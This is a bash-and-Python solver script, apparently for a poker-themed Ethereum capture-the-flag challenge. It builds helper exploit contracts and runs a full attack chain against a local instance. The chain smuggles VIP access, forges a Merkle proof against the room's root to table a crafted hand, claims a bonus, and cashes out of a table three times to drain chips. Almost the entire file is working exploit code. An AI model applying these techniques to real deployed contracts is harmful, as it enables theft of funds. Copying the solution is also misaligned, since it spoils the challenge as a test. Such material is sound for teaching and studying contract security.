#!/usr/bin/env bash
set -euo pipefail

SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
CONTRACTS_DIR="$SCRIPT_DIR/src/contracts"

DEFAULT_RPC="http://localhost:8557/b7c8288d-6101-40ae-876b-cc53fd016af1"
DEFAULT_PK="2526a0536af11d2348ac779dcc7e3eef13552f13a66973312ca7824956067f83"
DEFAULT_SETUP_ADDR="0xdbc14Cc54aB5de9e853Bbb2c87dBb73c92B4A64d"
DEFAULT_WALLET="0x7F546197A7f5Be54538a25b267B0E8A3F043271D"

RPC="${RPC:-${1:-$DEFAULT_RPC}}"
PK="${PK:-${2:-$DEFAULT_PK}}"
SETUP_ADDR="${SETUP_ADDR:-${3:-$DEFAULT_SETUP_ADDR}}"
EXPECTED_WALLET="${EXPECTED_WALLET:-$DEFAULT_WALLET}"
MINT_BATCH="${MINT_BATCH:-40}"
REQUIRED_ARTIFACTS=(
  "src/contracts/out/Setup.sol/Setup.json"
  "src/contracts/out/VelvetPokerRoom.sol/VelvetPokerRoom.json"
  "src/contracts/out/CashGameTable.sol/CashGameTable.json"
  "src/contracts/out/lib/Token.sol/HouseChips.json"
  "src/contracts/out/ExploitHelpers.sol/VIPSmuggler.json"
  "src/contracts/out/ExploitHelpers.sol/PitBossRunner.json"
)

if [[ -z "$RPC" || -z "$PK" || -z "$SETUP_ADDR" ]]; then
  echo "usage: RPC=... PK=... SETUP_ADDR=... $0"
  echo "   or: $0 <rpc> <private-key> <setup-address>"
  exit 1
fi

is_foundry_forge() {
  local bin="$1"
  "$bin" --version 2>/dev/null | grep -qi "foundry"
}

build_with_py_solcx() {
  echo "[*] Building contracts with py-solc-x..."
  export CONTRACTS_DIR
  python3 -u - <<'PY'
import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

root = Path(os.environ["CONTRACTS_DIR"])
out_dir = root / "out"

def ensure_module(module: str, package: str):
    try:
        __import__(module)
    except ModuleNotFoundError:
        subprocess.check_call([sys.executable, "-m", "pip", "install", package])

ensure_module("solcx", "py-solc-x")

import solcx

solcx.install_solc("0.8.28")
solcx.set_solc_version("0.8.28")

sources = {}
for path in root.rglob("*.sol"):
    if not path.is_file():
        continue
    if out_dir in path.parents:
        continue
    rel = path.relative_to(root).as_posix()
    sources[rel] = {"content": path.read_text()}

compiled = solcx.compile_standard(
    {
        "language": "Solidity",
        "sources": sources,
        "settings": {
            "optimizer": {"enabled": True, "runs": 200},
            "outputSelection": {
                "*": {
                    "*": ["abi", "evm.bytecode.object"]
                }
            },
        },
    },
    base_path=str(root),
    allow_paths=str(root),
)

errors = compiled.get("errors", [])
for err in errors:
    if err.get("severity") == "error":
        print(err["formattedMessage"], file=sys.stderr)
if any(err.get("severity") == "error" for err in errors):
    raise SystemExit(1)

if out_dir.exists():
    shutil.rmtree(out_dir)
out_dir.mkdir(parents=True, exist_ok=True)

for source_name, contracts in compiled["contracts"].items():
    source_out = out_dir / source_name
    source_out.mkdir(parents=True, exist_ok=True)
    for contract_name, artifact in contracts.items():
        payload = {
            "abi": artifact["abi"],
            "bytecode": {"object": artifact["evm"]["bytecode"]["object"]},
        }
        (source_out / f"{contract_name}.json").write_text(json.dumps(payload))
PY
}

have_required_artifacts() {
  local path
  for path in "${REQUIRED_ARTIFACTS[@]}"; do
    [[ -f "$path" ]] || return 1
  done
  return 0
}

FOUNDRY_FORGE=""
if [[ -n "${FORGE_BIN:-}" ]] && [[ -x "${FORGE_BIN:-}" ]] && is_foundry_forge "$FORGE_BIN"; then
  FOUNDRY_FORGE="$FORGE_BIN"
elif command -v forge >/dev/null 2>&1 && is_foundry_forge "$(command -v forge)"; then
  FOUNDRY_FORGE="$(command -v forge)"
elif [[ -x "$HOME/.foundry/bin/forge" ]] && is_foundry_forge "$HOME/.foundry/bin/forge"; then
  FOUNDRY_FORGE="$HOME/.foundry/bin/forge"
fi

if [[ -n "$FOUNDRY_FORGE" ]]; then
  echo "[*] Building contracts with Foundry..."
  (
    cd "$CONTRACTS_DIR"
    "$FOUNDRY_FORGE" build >/dev/null
  )
elif ! have_required_artifacts; then
  build_with_py_solcx
fi

export RPC
export PK
export SETUP_ADDR
export EXPECTED_WALLET
export MINT_BATCH
export ARTIFACT_DIR="$CONTRACTS_DIR/out"

echo "[*] Launching solver..."
python3 -u - <<'PY'
import json
import os
import time
from pathlib import Path

from eth_abi import encode
from eth_account import Account
from web3 import Web3

RPC = os.environ["RPC"]
PK = os.environ["PK"]
SETUP_ADDR = Web3.to_checksum_address(os.environ["SETUP_ADDR"])
EXPECTED_WALLET = Web3.to_checksum_address(os.environ["EXPECTED_WALLET"])
ARTIFACT_DIR = Path(os.environ["ARTIFACT_DIR"])
MINT_BATCH = int(os.environ["MINT_BATCH"])

w3 = Web3(Web3.HTTPProvider(RPC))
acct = Account.from_key(PK)
player = acct.address

print(f"[*] Setup:  {SETUP_ADDR}")
print(f"[*] Player: {player}")

if Web3.to_checksum_address(player) != EXPECTED_WALLET:
    raise RuntimeError(f"private key resolves to {player}, expected {EXPECTED_WALLET}")


def load_artifact(rel_path: str):
    data = json.loads((ARTIFACT_DIR / rel_path).read_text())
    return data["abi"], data["bytecode"]["object"]


def tx_params(gas: int):
    return {
        "from": player,
        "nonce": w3.eth.get_transaction_count(player),
        "gas": gas,
        "gasPrice": w3.eth.gas_price,
    }


def send_tx(call, label: str, gas: int = 2_000_000):
    tx = call.build_transaction(tx_params(gas))
    signed = acct.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    print(f"[*] Sent {label}: {tx_hash.hex()}")
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    if receipt.status != 1:
        raise RuntimeError(f"{label} reverted: {tx_hash.hex()}")
    return receipt


def send_raw_tx(tx, label: str):
    signed = acct.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    print(f"[*] Sent {label}: {tx_hash.hex()}")
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    if receipt.status != 1:
        raise RuntimeError(f"{label} reverted: {tx_hash.hex()}")
    return receipt


def deploy(abi, bytecode, args, label: str, gas: int = 4_000_000):
    contract = w3.eth.contract(abi=abi, bytecode=bytecode)
    tx = contract.constructor(*args).build_transaction(tx_params(gas))
    signed = acct.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    print(f"[*] Deploying {label}: {tx_hash.hex()}")
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    if receipt.status != 1:
        raise RuntimeError(f"{label} deployment reverted: {tx_hash.hex()}")
    return w3.eth.contract(address=receipt.contractAddress, abi=abi)


def hash_node(left: bytes, right: bytes) -> bytes:
    return Web3.keccak(left + right)


def enc_hash(types, values) -> bytes:
    return Web3.keccak(encode(types, values))


def merkleize(nodes):
    n = 1
    while n < len(nodes):
        n <<= 1
    cache = list(nodes) + [b"\x00" * 32] * (n - len(nodes))
    n //= 2
    while n > 0:
        for i in range(n):
            left = cache[2 * i]
            right = cache[2 * i + 1]
            if right == b"\x00" * 32:
                if left == b"\x00" * 32:
                    cache[i] = b"\x00" * 32
                else:
                    cache[i] = hash_node(left, left)
            else:
                cache[i] = hash_node(left, right)
        n //= 2
    return cache[0]


def merkleize_hand(hand):
    return merkleize(
        [
            enc_hash(["uint256"], [hand[0]]),
            enc_hash(["uint256"], [hand[1]]),
            enc_hash(["uint256"], [hand[2]]),
            enc_hash(["uint256"], [hand[3]]),
        ]
    )


def side_pot_roots(side_pot):
    h0 = enc_hash(["uint256"], [side_pot[0]])
    h1 = enc_hash(["bytes32"], [side_pot[1]])
    h2 = enc_hash(["uint256"], [side_pot[2]])
    h3 = enc_hash(["uint256"], [side_pot[3]])
    h4 = enc_hash(["uint256"], [side_pot[4]])
    h5 = enc_hash(["uint256"], [side_pot[5]])
    h6 = enc_hash(["bool"], [side_pot[6]])
    left_half = hash_node(hash_node(h0, h1), hash_node(h2, h3))
    right_half = hash_node(hash_node(h4, h5), hash_node(h6, h6))
    root = hash_node(left_half, right_half)
    return left_half, right_half, root


def advance_chain(seconds: int):
    for method, params in (
        ("evm_increaseTime", [seconds]),
        ("anvil_increaseTime", [seconds]),
    ):
        try:
            response = w3.provider.make_request(method, params)
        except Exception:
            continue
        if "error" not in response:
            break

    for method in ("evm_mine", "anvil_mine"):
        try:
            response = w3.provider.make_request(method, [])
        except Exception:
            continue
        if "error" not in response:
            print(f"[*] Advanced chain time by {seconds}s via {method}")
            return

    time.sleep(max(seconds, 1))
    send_raw_tx(
        {
            "from": player,
            "to": player,
            "value": 0,
            "nonce": w3.eth.get_transaction_count(player),
            "gas": 21_000,
            "gasPrice": w3.eth.gas_price,
        },
        "self-mine",
    )
    print(f"[*] Advanced chain time by {seconds}s via self-tx fallback")


SETUP_ABI, _ = load_artifact("Setup.sol/Setup.json")
ROOM_ABI, _ = load_artifact("VelvetPokerRoom.sol/VelvetPokerRoom.json")
CHIPS_ABI, _ = load_artifact("lib/Token.sol/HouseChips.json")
TABLE_ABI, _ = load_artifact("CashGameTable.sol/CashGameTable.json")
VIP_ABI, VIP_BYTECODE = load_artifact("ExploitHelpers.sol/VIPSmuggler.json")
RUNNER_ABI, RUNNER_BYTECODE = load_artifact("ExploitHelpers.sol/PitBossRunner.json")

setup = w3.eth.contract(address=SETUP_ADDR, abi=SETUP_ABI)
poker_room_addr = Web3.to_checksum_address(setup.functions.pokerRoom().call())
chips_addr = Web3.to_checksum_address(setup.functions.chips().call())
cash_table_addr = Web3.to_checksum_address(setup.functions.cashTable().call())

poker_room = w3.eth.contract(address=poker_room_addr, abi=ROOM_ABI)
chips = w3.eth.contract(address=chips_addr, abi=CHIPS_ABI)
cash_table = w3.eth.contract(address=cash_table_addr, abi=TABLE_ABI)

print(f"[*] Poker room: {poker_room_addr}")
print(f"[*] Chips:      {chips_addr}")
print(f"[*] Cash table: {cash_table_addr}")

if setup.functions.isSolved().call({"from": player}):
    print("[+] Instance already solved")
    raise SystemExit(0)

if not poker_room.functions.vipPass(player).call():
    deploy(VIP_ABI, VIP_BYTECODE, [poker_room_addr], "VIPSmuggler")
else:
    print("[*] VIP access already unlocked")

shark = poker_room.functions.sharkOf(player).call()
if shark[1] == 0:
    send_tx(poker_room.functions.registerShark(), "registerShark")
else:
    print("[*] Shark already registered")

if poker_room.functions.tableOf(player).call() == 0:
    send_tx(poker_room.functions.joinTable(0), "joinTable")
else:
    print("[*] Already seated at a table")

pit_boss = poker_room.functions.getPitBoss().call()
if pit_boss[2]:
    runner = deploy(RUNNER_ABI, RUNNER_BYTECODE, [poker_room_addr], "PitBossRunner")
    send_tx(poker_room.functions.appointRunner(runner.address), "appointRunner")

    side_pot0 = poker_room.functions.getSidePot(0).call()
    target_power = 129
    start_charge = side_pot0[4]
    max_heat = poker_room.functions.MAX_HEAT().call()

    minted = 0
    while minted < target_power:
        batch = min(MINT_BATCH, target_power - minted)
        send_tx(runner.functions.prime(batch, 1, max_heat), f"prime({batch})")
        send_tx(poker_room.functions.dealMarkedHand(1, max_heat), f"dealMarkedHand batch={batch}", gas=20_000_000)
        minted += batch

    needed = target_power - start_charge
    full = needed // max_heat
    remainder = needed % max_heat
    extra_id = None
    if remainder > 0:
        extra_id = poker_room.functions.getHandCount().call()
        send_tx(poker_room.functions.dealHand(1, remainder), f"dealHand remainder={remainder}")

    hand_ids = [i + 1 for i in range(full)]
    if remainder > 0:
        hand_ids.append(extra_id)

    shuffle_payload = poker_room.functions.sweetenJackpotBatch(hand_ids)._encode_transaction_data()
    send_tx(poker_room.functions.shuffleDeck(shuffle_payload), "shuffleDeck(sweetenJackpotBatch)", gas=8_000_000)

    side_pot0 = poker_room.functions.getSidePot(0).call()
    side_pot1 = poker_room.functions.getSidePot(1).call()
    left_half, _, side_pot0_root = side_pot_roots(side_pot0)
    _, _, side_pot1_root = side_pot_roots(side_pot1)

    proof = [left_half, side_pot1_root]
    node = hash_node(side_pot0_root, side_pot1_root)
    for _ in range(2, 7):
        proof.append(node)
        node = hash_node(node, node)
    side_pot_root = node

    hand_count = min(poker_room.functions.getHandCount().call(), 128)
    hand_hashes = []
    for i in range(hand_count):
        hand_hashes.append(merkleize_hand(poker_room.functions.getHand(i).call()))
    hand_hashes.extend([b"\x00" * 32] * (128 - hand_count))
    hands_root = merkleize(hand_hashes)
    proof.append(hands_root)

    left_world = hash_node(
        enc_hash(["string"], [poker_room.functions.roomName().call()]),
        enc_hash(["uint256"], [1]),
    )
    proof.append(left_world)

    expected_root = hash_node(left_world, hash_node(side_pot_root, hands_root))
    actual_root = poker_room.functions.roomRoot().call()
    if expected_root != actual_root:
        raise RuntimeError("constructed proof does not match roomRoot")

    target_hand = (
        target_power,
        side_pot0[5],
        1 if side_pot0[6] else 0,
        1 if side_pot0[6] else 0,
    )
    send_tx(poker_room.functions.tableHand(target_hand, proof), "tableHand", gas=5_000_000)
    send_tx(poker_room.functions.callTheHouse(), "callTheHouse", gas=2_000_000)
else:
    print("[*] Pit boss already cleaned out")

if not setup.functions.bonusClaimed().call():
    send_tx(setup.functions.cashHighRollerBonus(), "cashHighRollerBonus")
else:
    print("[*] High roller bonus already claimed")

chip_balance = chips.functions.balanceOf(player).call()
print(f"[*] Chips after pit boss clear: {Web3.from_wei(chip_balance, 'ether')}")

bonus_amount = setup.functions.HIGH_ROLLER_BONUS().call()
if chip_balance < bonus_amount:
    raise RuntimeError(
        "player chip balance is below the expected bonus amount; this instance was likely reused and should be restarted"
    )

send_tx(chips.functions.approve(cash_table_addr, 2**256 - 1), "approve(CHIP)")
table_id = cash_table.functions.nextTableId().call()
send_tx(cash_table.functions.openTable(bonus_amount, 1, 0), "openTable")
send_tx(cash_table.functions.buySeat(table_id), "buySeat")

_, start_time, _ = cash_table.functions.getTable(table_id).call()
latest = w3.eth.get_block("latest").timestamp
if latest < start_time:
    advance_chain(start_time - latest + 1)

for i in range(3):
    send_tx(cash_table.functions.cashOut(table_id), f"cashOut #{i + 1}")

final_balance = chips.functions.balanceOf(player).call()
print(f"[+] Final chips: {Web3.from_wei(final_balance, 'ether')}")
print(f"[+] Pit boss seated: {poker_room.functions.getPitBoss().call()[2]}")
print(f"[+] Solved: {setup.functions.isSolved().call({'from': player})}")
PY
